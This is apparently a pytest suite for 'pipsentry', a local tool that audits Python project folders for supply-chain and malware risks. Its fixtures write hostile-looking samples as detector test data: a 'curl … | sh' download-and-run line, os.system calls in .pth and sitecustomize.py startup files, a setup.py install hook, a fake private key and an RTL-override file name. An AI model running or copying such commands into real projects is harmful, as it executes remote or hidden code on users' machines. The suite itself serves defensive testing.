"""Exercise the audit with synthetic files. Never invoke a real OS prompt in CI."""

import json
import os
import sys
import zipfile
from types import SimpleNamespace

import pytest

from pipsentry import audit, auth
from pipsentry.cli import main


@pytest.fixture
def authorized(monkeypatch):
    calls = []
    monkeypatch.setattr(auth, "authorize", lambda: calls.append(True) or True)
    monkeypatch.setattr(
        "pipsentry.cli.PyPIClient", lambda *a, **kw: pytest.fail("network client")
    )
    return calls


def test_denied_before_directory_access(tmp_path, monkeypatch, capsys):
    monkeypatch.setattr(auth, "authorize", lambda: False)
    monkeypatch.setattr(
        audit._Audit, "walk", lambda *_: pytest.fail("read before authorization")
    )
    assert (
        main(["audit", str(tmp_path / "not-a-folder"), "--json", "--require-auth"]) == 3
    )
    output = capsys.readouterr()
    assert not output.out and "cancelled" in output.err


@pytest.mark.parametrize(
    "success,error", [(True, None), (False, None), (True, "failure")]
)
def test_mac_verification_requires_os_success_and_fresh_context(
    monkeypatch, success, error
):
    contexts = []

    class Context:
        @classmethod
        def alloc(cls):
            contexts.append(cls())
            return contexts[-1]

        def init(self):
            return self

        def canEvaluatePolicy_error_(self, policy, unused):
            assert policy == 2
            return True, None

        def evaluatePolicy_localizedReason_reply_(self, policy, reason, reply):
            assert "PipSentry" in reason
            reply(success, error)

        def invalidate(self):
            self.closed = True

    monkeypatch.setitem(
        sys.modules,
        "LocalAuthentication",
        SimpleNamespace(LAContext=Context, LAPolicyDeviceOwnerAuthentication=2),
    )
    for _ in range(2):
        assert auth._mac() is (success and error is None)
    assert len(contexts) == 2 and all(c.closed for c in contexts)


@pytest.mark.parametrize("failure", [OSError(), ImportError(), KeyboardInterrupt()])
def test_native_auth_error_fails_closed(monkeypatch, failure):
    def fail():
        raise failure

    monkeypatch.setattr(auth, "sys", SimpleNamespace(platform="darwin"))
    monkeypatch.setattr(auth, "_mac", fail)
    assert not auth.authorize()


def test_one_command_no_side_effects_or_snippets(
    tmp_path, monkeypatch, authorized, capsys
):
    monkeypatch.chdir(tmp_path)
    (tmp_path / "main.py").write_text("x = 1\n")
    assert main(["audit", "--require-auth"]) == 0
    assert "Files 1 • Folders 1 • Python 1 • " in capsys.readouterr().out
    (tmp_path / "requirements.txt").write_text("reqeusts\n")
    (tmp_path / ".env").write_text("SECRET=demo-private\n")
    (tmp_path / "setup.py").write_text(
        'import subprocess\nsubprocess.run(["echo","demo-private"])\n'
    )
    (tmp_path / "startup.pth").write_text("import os; os.system('echo demo-private')\n")
    (tmp_path / "hidden").mkdir()
    (tmp_path / "hidden" / ".ssh").mkdir()
    (tmp_path / "hidden" / ".ssh" / "id_rsa").write_text(
        "-----BEGIN OPENSSH PRIVATE KEY-----\ndemo-private"
    )
    (tmp_path / "picture.jpg").write_bytes(b"MZ" + bytes(200))
    (tmp_path / "invoice.pdf.exe").write_bytes(b"")
    (tmp_path / "autostart").mkdir()
    (tmp_path / "autostart" / "run.ps1").write_text("Write-Output demo-private")
    (tmp_path / "tool.sh").write_text("curl https://example.invalid | sh\n")
    (tmp_path / "demo\u202efdp.exe").write_bytes(b"")
    original = {p: p.read_bytes() for p in tmp_path.rglob("*") if p.is_file()}
    assert main(["audit", "--json", "--require-auth"]) == 1
    output = capsys.readouterr()
    assert "demo-private" not in output.out + output.err
    report = json.loads(output.out)
    assert report["summary"]["files"] == len(original)
    assert report["summary"]["gaps"] == 0
    flags = {f["check"] for f in report["findings"]}
    assert {
        "sensitive_file",
        "credential_folder",
        "private_key",
        "deceptive_name",
        "typosquat",
        "install_hook",
        "disguised_executable",
        "startup_folder",
        "automatic_execution",
        "startup_execution",
        "shell_download",
    } <= flags
    assert all(f["path"] and f["reason"] for f in report["findings"])
    assert all(not os.path.isabs(f["path"]) for f in report["findings"])
    assert {p: p.read_bytes() for p in tmp_path.rglob("*") if p.is_file()} == original
    assert authorized == [True, True]


def test_terminal_groups_lower_severities_and_keeps_all_high_paths(
    tmp_path, authorized, capsys
):
    for name in ("first.sh", "second.sh"):
        (tmp_path / name).write_text("# comment\ncurl https://example.invalid | sh\n")
    for name in (".env", ".npmrc", "credentials.json"):
        (tmp_path / name).touch()
    (tmp_path / "startup").mkdir()
    (tmp_path / "requirements.txt").write_text("requests\nflask\n")
    for index in range(100):
        (tmp_path / f"settings{index}.py").write_text('import os\nos.getenv("HOME")\n')

    assert main(["audit", str(tmp_path)]) == 1
    text = capsys.readouterr().out
    assert "High 2 • Medium 4 • Low 102" in text
    assert text.count("[HIGH]") == 2
    for name in ("first.sh", "second.sh"):
        assert f"[HIGH] {name}:2  shell_download" in text
    assert "download-and-run" in text
    medium, low = text.split("Medium findings by type")[1].split("Low findings by type")
    assert medium.index("3 × Files that may contain credentials") < medium.index(
        "1 × Startup folders"
    )
    assert low.index("100 × Environment variable access") < low.index(
        "2 × Unpinned dependencies"
    )
    assert "--json" in text
    assert main(["audit", str(tmp_path), "--json"]) == 1
    report = json.loads(capsys.readouterr().out)
    assert len(report["findings"]) == 108
    for item in report["findings"]:
        if item["severity"] != "high":
            assert item["path"] not in text


def test_bad_manifest_private_warning(tmp_path, authorized, capsys):
    (tmp_path / "requirements.txt").write_text(
        "--index-url https://secret@private.invalid\n"
    )
    assert main(["audit", str(tmp_path)]) == 1
    report = capsys.readouterr().out
    assert "private.invalid" not in report and "secret" not in report
    assert "requirements.txt" not in report
    assert "Coverage gaps 1" in report and "1 × Incomplete checks" in report
    assert main(["audit", str(tmp_path), "--json"]) == 1
    details = capsys.readouterr().out
    assert "private.invalid" not in details and "secret" not in details
    assert "requirements.txt:1" in details


def test_nested_build_hook_and_archive(tmp_path, authorized, capsys):
    project = tmp_path / "project"
    project.mkdir()
    (project / "pyproject.toml").write_text('[tool.poetry.build]\nscript="hook.py"')
    (project / "hook.py").write_text(
        'import subprocess\nsubprocess.run(["echo","test"])\n'
    )
    with zipfile.ZipFile(project / "example.whl", "w") as z:
        z.writestr("sitecustomize.py", "import os\nos.system('echo not-run')\n")
    assert main(["audit", str(tmp_path), "--json"]) == 1
    checks = {
        (f["check"], f["path"]) for f in json.loads(capsys.readouterr().out)["findings"]
    }
    assert ("install_hook", "project/hook.py") in checks
    assert ("startup_execution", "project/example.whl!sitecustomize.py") in checks


def test_links_and_special_files_never_opened(tmp_path, authorized, capsys):
    folder = tmp_path / "root"
    folder.mkdir()
    (tmp_path / "secret.py").write_text("import os\nos.system('echo secret')")
    (folder / "link").symlink_to(tmp_path, target_is_directory=True)
    if hasattr(os, "mkfifo"):
        os.mkfifo(folder / "pipe")
    assert main(["audit", str(folder), "--json"]) == 1
    data = json.loads(capsys.readouterr().out)
    assert data["summary"]["files"] == 0
    assert all(f["coverage_gap"] for f in data["findings"])
    assert main(["audit", str(folder / "link")]) == 2


def test_bounded_batches_and_parse_failures(tmp_path, authorized, capsys, monkeypatch):
    monkeypatch.setattr(audit, "MAX_BATCH_FILES", 1)
    for name in ["first.py", "second.py"]:
        (tmp_path / name).write_text("broken(")
    assert main(["audit", str(tmp_path), "--json"]) == 1
    data = json.loads(capsys.readouterr().out)
    assert data["summary"]["gaps"] == 2
    assert {f["path"] for f in data["findings"]} == {"first.py", "second.py"}


def test_no_silent_truncation(tmp_path, authorized, capsys, monkeypatch):
    monkeypatch.setattr(audit, "MAX_ALERTS", 1)
    (tmp_path / ".env").touch()
    (tmp_path / ".npmrc").touch()
    assert main(["audit", str(tmp_path), "--json"]) == 1
    data = json.loads(capsys.readouterr().out)
    assert len(data["findings"]) == data["summary"]["omitted"] == 1


@pytest.mark.skipif(os.name == "nt", reason="POSIX permissions")
def test_dangerous_permissions(tmp_path, authorized, capsys):
    f = tmp_path / "binary"
    f.touch()
    f.chmod(0o4777)
    assert main(["audit", str(tmp_path), "--json"]) == 1
    data = json.loads(capsys.readouterr().out)
    assert {"privileged", "world_writable"} == {
        item["check"] for item in data["findings"]
    }


def test_python_import_typos_without_install_or_registry(tmp_path, authorized, capsys):
    (tmp_path / "main.py").write_text(
        "import os, reqeusts\nfrom requests import Session\n"
    )
    assert main(["audit", str(tmp_path), "--json"]) == 0
    [issue] = json.loads(capsys.readouterr().out)["findings"]
    assert issue["check"] == "typosquat" and issue["line"] == 1
    (tmp_path / "reqeusts.py").touch()
    assert main(["audit", str(tmp_path), "--json"]) == 0
    assert not json.loads(capsys.readouterr().out)["findings"]


@pytest.mark.parametrize("matching", [True, False])
def test_local_artifact_against_pinned_hash(tmp_path, authorized, capsys, matching):
    import hashlib

    archive = tmp_path / "demo-1.0-py3-none-any.whl"
    with zipfile.ZipFile(archive, "w") as z:
        z.writestr("demo/__init__.py", "")
    digest = hashlib.sha256(archive.read_bytes()).hexdigest() if matching else "0" * 64
    (tmp_path / "requirements.txt").write_text(f"demo==1 --hash=sha256:{digest}\n")
    assert main(["audit", str(tmp_path), "--json"]) == int(not matching)
    issues = json.loads(capsys.readouterr().out)["findings"]
    assert any(f["check"] == "hash_mismatch" for f in issues) == (not matching)


def test_requirements_link_not_followed_even_within_project(
    tmp_path, authorized, capsys
):
    (tmp_path / "requirements.txt").write_text("-r deps.txt\n")
    (tmp_path / "private.txt").write_text("reqeusts\n")
    (tmp_path / "deps.txt").symlink_to(tmp_path / "private.txt")
    assert main(["audit", str(tmp_path), "--json"]) == 1
    text = capsys.readouterr().out
    assert "linked requirements" in text and "reqeusts" not in text


def test_unc_includes_are_never_resolved(tmp_path, authorized, capsys):
    (tmp_path / "requirements.txt").write_text(
        "-r \\\\example.invalid\\private\\deps.txt\n"
    )
    assert main(["audit", str(tmp_path), "--json"]) == 1
    text = capsys.readouterr().out
    assert "example.invalid" not in text


def test_parser_failure_marks_every_pending_source(
    tmp_path, authorized, capsys, monkeypatch
):
    from pipsentry.models import Finding

    (tmp_path / "a.py").touch()
    (tmp_path / "b.py").touch()
    monkeypatch.setattr(
        audit,
        "inspect_sources",
        lambda _: [Finding("incomplete", "failed", "Python source batch")],
    )
    assert main(["audit", str(tmp_path), "--json"]) == 1
    assert json.loads(capsys.readouterr().out)["summary"]["gaps"] == 2


@pytest.mark.parametrize(
    "outcome", [True, False, OSError("unavailable"), KeyboardInterrupt()]
)
def test_windows_hello_gates_html_export(tmp_path, monkeypatch, outcome):
    from pipsentry import windows_hello

    calls = []

    def verify(reason):
        calls.append(reason)
        if isinstance(outcome, BaseException):
            raise outcome
        return outcome

    monkeypatch.setattr(auth, "sys", SimpleNamespace(platform="win32"))
    monkeypatch.setattr(windows_hello, "verify", verify)
    report = tmp_path / "report.html"
    code = main(["audit", str(tmp_path), "--html", str(report), "--require-auth"])
    assert calls == [auth.REASON]
    assert code == (0 if outcome is True else 3)
    assert report.exists() == (outcome is True)


def test_windows_reparse_point_skipped(tmp_path, authorized, monkeypatch, capsys):
    import stat

    target = tmp_path / "linked.py"
    target.touch()
    monkeypatch.setattr(
        audit,
        "_entry_stat",
        lambda entry: SimpleNamespace(
            st_mode=stat.S_IFREG, st_file_attributes=stat.FILE_ATTRIBUTE_REPARSE_POINT
        ),
    )
    monkeypatch.setattr(audit, "_read", lambda *args: pytest.fail("read reparse point"))
    assert main(["audit", str(tmp_path), "--json"]) == 1
    result = json.loads(capsys.readouterr().out)
    assert result["summary"]["gaps"] == 1
    assert result["summary"]["files"] == 0
